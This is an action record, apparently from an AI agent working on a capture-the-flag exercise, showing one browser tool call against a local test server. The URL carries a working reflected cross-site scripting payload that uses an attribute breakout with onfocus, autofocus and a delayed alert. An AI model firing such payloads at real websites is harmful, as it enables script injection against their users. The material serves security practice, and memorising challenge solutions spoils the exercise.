# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, open setTimeout-delayed payload URL so page loads without alert blocking, then eval to check DOM state","directly_call_identifier":"browser_open_settimeout_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-flag-capture","timeout":15,"url":"http://127.0.0.1:32834/page?name=%22%20onfocus%3DsetTimeout(function()%7Balert('X'+'SS')%7D%2C500)%20autofocus%20x%3D%22"}}
```

